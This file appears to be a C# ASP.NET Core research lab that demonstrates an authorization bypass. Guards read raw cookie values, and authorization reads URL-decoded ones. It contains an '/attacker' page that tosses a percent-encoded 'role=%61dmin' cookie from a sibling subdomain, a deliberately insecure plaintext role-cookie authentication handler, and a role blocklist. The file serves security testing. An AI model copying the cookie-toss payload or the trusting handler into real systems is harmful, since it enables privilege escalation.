// EOP-487 R1 synthetic/inert lab. Loopback only. No real service or credential.
// Stock APIs under test:
//   helper: Request.GetTypedHeaders().Cookie  (Microsoft.Net.Http.Headers.CookieHeaderValue, raw values, duplicates preserved)
//   action: Request.Cookies                   (RequestCookieCollection, Uri.UnescapeDataString, OrdinalIgnoreCase, duplicate last-wins)
// The guards and the plaintext role-cookie authorization consumer are MODELED APP SHAPE.
using System.Collections.Concurrent;
using System.Security.Claims;
using System.Text.Encodings.Web;
using System.Text.Json;
using Microsoft.AspNetCore.Authentication;
using Microsoft.AspNetCore.Authorization;
using Microsoft.AspNetCore.Identity;
using Microsoft.Extensions.Options;

var port = int.Parse(Environment.GetEnvironmentVariable("EOP487_PORT") ?? "5977");
var bind = Environment.GetEnvironmentVariable("EOP487_BIND") ?? "127.0.0.1";
var stateDir = Environment.GetEnvironmentVariable("EOP487_STATE") ?? Path.Combine(Path.GetTempPath(), "eop487-r1-state");
var attackerHost = Environment.GetEnvironmentVariable("EOP487_ATTACKER_HOST") ?? "attacker.lab.test";
var appHost = Environment.GetEnvironmentVariable("EOP487_APP_HOST") ?? "app.lab.test";
Directory.CreateDirectory(stateDir);
var store = new FileAccountStore(Path.Combine(stateDir, "accounts.json"));
var hasher = new PasswordHasher<Account>();
var sessions = new ConcurrentDictionary<string, string>(StringComparer.Ordinal);
var records = new ConcurrentDictionary<string, object>(StringComparer.Ordinal);
var allowedRoles = new HashSet<string>(StringComparer.OrdinalIgnoreCase) { "guest", "user", "viewer" };
var blockedRoles = new HashSet<string>(StringComparer.OrdinalIgnoreCase) { "admin", "administrator", "root", "owner", "superuser" };

var builder = WebApplication.CreateBuilder();
builder.Logging.SetMinimumLevel(LogLevel.Warning);
builder.WebHost.UseUrls($"http://{bind}:{port}");
builder.Services.AddAuthentication("PlainRoleCookie")
    .AddScheme<AuthenticationSchemeOptions, PlainRoleCookieHandler>("PlainRoleCookie", _ => { });
builder.Services.AddAuthorization(o =>
{
    o.AddPolicy("AdminOnly", p => p.RequireAuthenticatedUser().RequireRole("admin"));
});

var app = builder.Build();

app.UseRouting();

// Record what the server actually received for browser and multi-header evidence.
app.Use(async (ctx, next) =>
{
    await next();
    var path = ctx.Request.Path.Value ?? "";
    if (path is "/admin-typed" or "/admin-parsed" or "/authz-admin")
    {
        records[path] = new
        {
            path,
            cookieHeader = ctx.Request.Headers.Cookie.ToString(),
            cookieHeaderValues = ctx.Request.Headers.Cookie.ToArray(),
            status = ctx.Response.StatusCode,
            typed = TypedList(ctx),
            parsedRole = ctx.Request.Cookies["role"],
            typedFirstRole = FirstTypedRole(ctx),
        };
    }
});

// Modeled typed-raw-value guard in front of the stock authorization pipeline.
app.Use(async (ctx, next) =>
{
    var path = ctx.Request.Path.Value ?? "";
    if (path == "/authz-admin")
    {
        if (TypedRoleRejects(ctx, v => string.Equals(v, "admin", StringComparison.Ordinal)))
        {
            ctx.Response.StatusCode = 403;
            ctx.Response.ContentType = "text/plain";
            await ctx.Response.WriteAsync("GUARD_DENIED");
            return;
        }
    }
    else if (path == "/authz-admin-parsed")
    {
        if (ctx.Request.Cookies["role"] == "admin")
        {
            ctx.Response.StatusCode = 403;
            ctx.Response.ContentType = "text/plain";
            await ctx.Response.WriteAsync("GUARD_DENIED");
            return;
        }
    }
    await next();
});

app.UseAuthentication();
app.UseAuthorization();

app.MapGet("/info", (HttpContext ctx) =>
{
    return Results.Json(new
    {
        runtime = System.Runtime.InteropServices.RuntimeInformation.FrameworkDescription,
        runtimeVersion = Environment.Version.ToString(),
        os = System.Runtime.InteropServices.RuntimeInformation.OSDescription,
        arch = System.Runtime.InteropServices.RuntimeInformation.ProcessArchitecture.ToString(),
        aspnetCoreVersion = typeof(Microsoft.AspNetCore.Builder.WebApplication).Assembly.GetName().Version?.ToString(),
        httpAssemblyVersion = typeof(Microsoft.AspNetCore.Http.HttpContext).Assembly.GetName().Version?.ToString(),
        cookieHeaderValueVersion = typeof(Microsoft.Net.Http.Headers.CookieHeaderValue).Assembly.GetName().Version?.ToString(),
        typed = TypedList(ctx),
        parsedRole = ctx.Request.Cookies["role"],
    });
});

app.MapGet("/probe", (HttpContext ctx) =>
{
    return Results.Json(new
    {
        cookieHeader = ctx.Request.Headers.Cookie.ToString(),
        cookieHeaderValues = ctx.Request.Headers.Cookie.ToArray(),
        typed = TypedList(ctx),
        typedFirstRole = FirstTypedRole(ctx),
        parsedRole = ctx.Request.Cookies["role"],
        parsedCount = ctx.Request.Cookies.Count,
    });
});

// R0 arms.
app.MapGet("/admin-typed", (HttpContext ctx) =>
{
    if (TypedRoleRejects(ctx, v => string.Equals(v, "admin", StringComparison.Ordinal))) return GuardDenied();
    return ctx.Request.Cookies["role"] == "admin" ? AdminSecret() : EmptyForbidden();
});

app.MapGet("/admin-parsed", (HttpContext ctx) =>
{
    if (ctx.Request.Cookies["role"] == "admin") return GuardDenied();
    return EmptyForbidden();
});

app.MapGet("/admin-typed-first", (HttpContext ctx) =>
{
    var first = FirstTypedRole(ctx);
    if (first is not null && string.Equals(first, "admin", StringComparison.Ordinal)) return GuardDenied();
    return ctx.Request.Cookies["role"] == "admin" ? AdminSecret() : EmptyForbidden();
});

// Generalized raw-value guards (modeled app shape).
app.MapGet("/guard-exact-ci", (HttpContext ctx) =>
{
    if (TypedRoleRejects(ctx, v => string.Equals(v, "admin", StringComparison.OrdinalIgnoreCase))) return GuardDenied();
    return ctx.Request.Cookies["role"] == "admin" ? AdminSecret() : EmptyForbidden();
});

app.MapGet("/guard-substring", (HttpContext ctx) =>
{
    if (TypedRoleRejects(ctx, v => v.Contains("admin", StringComparison.OrdinalIgnoreCase))) return GuardDenied();
    return ctx.Request.Cookies["role"] == "admin" ? AdminSecret() : EmptyForbidden();
});

app.MapGet("/guard-prefix", (HttpContext ctx) =>
{
    if (TypedRoleRejects(ctx, v => v.StartsWith("admin", StringComparison.OrdinalIgnoreCase))) return GuardDenied();
    return ctx.Request.Cookies["role"] == "admin" ? AdminSecret() : EmptyForbidden();
});

app.MapGet("/guard-allowlist", (HttpContext ctx) =>
{
    if (TypedRoleRejects(ctx, v => !allowedRoles.Contains(v))) return GuardDenied();
    return ctx.Request.Cookies["role"] == "admin" ? AdminSecret() : EmptyForbidden();
});

app.MapGet("/guard-blocklist", (HttpContext ctx) =>
{
    if (TypedRoleRejects(ctx, v => blockedRoles.Contains(v))) return GuardDenied();
    return ctx.Request.Cookies["role"] == "admin" ? AdminSecret() : EmptyForbidden();
});

app.MapGet("/guard-header", (HttpContext ctx) =>
{
    if (ctx.Request.Headers.Cookie.ToString().Contains("admin", StringComparison.OrdinalIgnoreCase)) return GuardDenied();
    return ctx.Request.Cookies["role"] == "admin" ? AdminSecret() : EmptyForbidden();
});

// Correct-guard control: URL-decode each raw typed value before comparing, matching Request.Cookies.
app.MapGet("/guard-decode", (HttpContext ctx) =>
{
    if (TypedRoleRejects(ctx, v => string.Equals(Uri.UnescapeDataString(v), "admin", StringComparison.OrdinalIgnoreCase))) return GuardDenied();
    return ctx.Request.Cookies["role"] == "admin" ? AdminSecret() : EmptyForbidden();
});

// Modeled plaintext role-cookie authentication scheme feeding the STOCK ASP.NET Core authorization pipeline.
app.MapGet("/authz-admin", () => "STOCK_AUTHZ_ADMIN_SECRET").RequireAuthorization("AdminOnly");
app.MapGet("/authz-admin-parsed", () => "STOCK_AUTHZ_ADMIN_SECRET").RequireAuthorization("AdminOnly");

// State-changing admin action: create a privileged account in a file-backed synthetic user store.
app.MapPost("/admin-accounts", async (HttpContext ctx) =>
{
    if (TypedRoleRejects(ctx, v => string.Equals(v, "admin", StringComparison.Ordinal))) return GuardDenied();
    if (ctx.Request.Cookies["role"] != "admin") return EmptyForbidden();
    var req = await ctx.Request.ReadFromJsonAsync<CreateAccountRequest>();
    if (req is null || string.IsNullOrWhiteSpace(req.Username) || string.IsNullOrEmpty(req.Password)) return Results.BadRequest();
    var account = new Account { UserName = req.Username, Role = "admin" };
    account.PasswordHash = hasher.HashPassword(account, req.Password);
    var created = store.Upsert(account);
    return Results.Text(created ? "ACCOUNT_CREATED" : "ACCOUNT_UPDATED");
});

app.MapPost("/admin-accounts-parsed", async (HttpContext ctx) =>
{
    if (ctx.Request.Cookies["role"] == "admin") return GuardDenied();
    return EmptyForbidden();
});

// Normal credential login for the modeled app (stock PasswordHasher; no parser differential here).
app.MapPost("/login-admin", async (HttpContext ctx) =>
{
    var req = await ctx.Request.ReadFromJsonAsync<CreateAccountRequest>();
    if (req is null || string.IsNullOrWhiteSpace(req.Username) || string.IsNullOrEmpty(req.Password)) return Results.BadRequest();
    var account = store.Get(req.Username);
    if (account is null) return Results.StatusCode(401);
    var verify = hasher.VerifyHashedPassword(account, account.PasswordHash, req.Password);
    if (verify == PasswordVerificationResult.Failed) return Results.StatusCode(401);
    var sid = Guid.NewGuid().ToString("N");
    sessions[sid] = account.UserName;
    return Results.Json(new { session = sid, userName = account.UserName, role = account.Role, result = "LOGIN_OK" });
});

app.MapGet("/session-admin", (HttpContext ctx) =>
{
    var sid = ctx.Request.Headers["X-Session-Id"].ToString();
    if (string.IsNullOrEmpty(sid) || !sessions.TryGetValue(sid, out var userName)) return Results.StatusCode(401);
    var account = store.Get(userName);
    if (account is null || !string.Equals(account.Role, "admin", StringComparison.Ordinal)) return Results.StatusCode(403);
    return Results.Text("PERSISTED_ADMIN_WIN");
});

// Browser arm: app (host-only) legitimately issues role=guest; a sibling subdomain page sets a
// Domain=.lab.test cookie with the same name and a raw percent-encoded value, then navigates back.
app.MapGet("/issue-guest", (HttpContext ctx) =>
{
    ctx.Response.Headers.Append("Set-Cookie", "role=guest; Path=/; HttpOnly; SameSite=Lax");
    var mode = ctx.Request.Query["mode"].ToString();
    var target = ctx.Request.Query["target"].ToString();
    if (target is not ("/admin-typed" or "/admin-parsed" or "/authz-admin")) target = "/admin-typed";
    if (mode is not ("admin" or "pct61" or "pct6d")) mode = "pct61";
    var url = $"http://{attackerHost}:{port}/attacker?mode={mode}&target={Uri.EscapeDataString(target)}";
    return Results.Content($"<html><body>issued guest; redirecting<script>location.href='{url}';</script></body></html>", "text/html");
});

app.MapGet("/attacker", (HttpContext ctx) =>
{
    var mode = ctx.Request.Query["mode"].ToString();
    var target = ctx.Request.Query["target"].ToString();
    if (target is not ("/admin-typed" or "/admin-parsed" or "/authz-admin")) target = "/admin-typed";
    var value = mode switch
    {
        "admin" => "admin",
        "pct6d" => "ad%6din",
        _ => "%61dmin",
    };
    var dest = $"http://{appHost}:{port}{target}";
    var html = "<html><body>sibling subdomain cookie toss<script>"
        + "document.cookie='role=" + value + "; Domain=.lab.test; Path=/; SameSite=Lax';"
        + "location.href='" + dest + "';"
        + "</script></body></html>";
    return Results.Content(html, "text/html");
});

app.MapGet("/browser-record", () => Results.Json(records));
app.MapPost("/browser-record/clear", () => { records.Clear(); return Results.Text("CLEARED"); });

app.Run();

static List<string> TypedList(HttpContext ctx)
{
    var list = new List<string>();
    foreach (var c in ctx.Request.GetTypedHeaders().Cookie)
    {
        list.Add($"{c.Name.Value}={c.Value.Value}");
    }
    return list;
}

static string? FirstTypedRole(HttpContext ctx)
{
    foreach (var c in ctx.Request.GetTypedHeaders().Cookie)
    {
        if (string.Equals(c.Name.Value, "role", StringComparison.OrdinalIgnoreCase)) return c.Value.Value;
    }
    return null;
}

static bool TypedRoleRejects(HttpContext ctx, Func<string, bool> predicate)
{
    foreach (var c in ctx.Request.GetTypedHeaders().Cookie)
    {
        if (string.Equals(c.Name.Value, "role", StringComparison.OrdinalIgnoreCase)
            && predicate(c.Value.Value ?? string.Empty))
        {
            return true;
        }
    }
    return false;
}

static IResult GuardDenied() => Results.Text("GUARD_DENIED", statusCode: 403);
static IResult EmptyForbidden() => Results.StatusCode(403);
static IResult AdminSecret() => Results.Text("ADMIN_SECRET_COOKIE_PARSER_WIN");

public sealed class PlainRoleCookieHandler : AuthenticationHandler<AuthenticationSchemeOptions>
{
    public PlainRoleCookieHandler(IOptionsMonitor<AuthenticationSchemeOptions> options, ILoggerFactory logger, UrlEncoder encoder)
        : base(options, logger, encoder)
    {
    }

    protected override Task<AuthenticateResult> HandleAuthenticateAsync()
    {
        // MODELED APP SHAPE: the app's authentication scheme trusts a plaintext role cookie as its
        // identity input and reads it through the stock Request.Cookies parser.
        var role = Request.Cookies["role"];
        if (string.IsNullOrEmpty(role)) return Task.FromResult(AuthenticateResult.NoResult());
        var user = Request.Cookies["user"] ?? "anonymous";
        var claims = new List<Claim>
        {
            new(ClaimTypes.Name, user),
            new(ClaimTypes.Role, role),
        };
        var identity = new ClaimsIdentity(claims, Scheme.Name);
        var principal = new ClaimsPrincipal(identity);
        return Task.FromResult(AuthenticateResult.Success(new AuthenticationTicket(principal, Scheme.Name)));
    }
}

public sealed class CreateAccountRequest
{
    public string Username { get; set; } = "";
    public string Password { get; set; } = "";
}

public sealed class Account
{
    public string UserName { get; set; } = "";
    public string PasswordHash { get; set; } = "";
    public string Role { get; set; } = "";
}

public sealed class FileAccountStore
{
    private readonly string _path;
    private readonly object _lock = new();
    private readonly JsonSerializerOptions _json = new() { WriteIndented = true };

    public FileAccountStore(string path) => _path = path;

    private Dictionary<string, Account> Load()
    {
        if (!File.Exists(_path)) return new Dictionary<string, Account>(StringComparer.OrdinalIgnoreCase);
        var text = File.ReadAllText(_path);
        var loaded = JsonSerializer.Deserialize<Dictionary<string, Account>>(text) ?? new();
        return new Dictionary<string, Account>(loaded, StringComparer.OrdinalIgnoreCase);
    }

    public bool Upsert(Account account)
    {
        lock (_lock)
        {
            var data = Load();
            var created = !data.ContainsKey(account.UserName);
            data[account.UserName] = account;
            File.WriteAllText(_path, JsonSerializer.Serialize(data, _json));
            return created;
        }
    }

    public Account? Get(string name)
    {
        lock (_lock)
        {
            var data = Load();
            return data.TryGetValue(name, out var account) ? account : null;
        }
    }
}
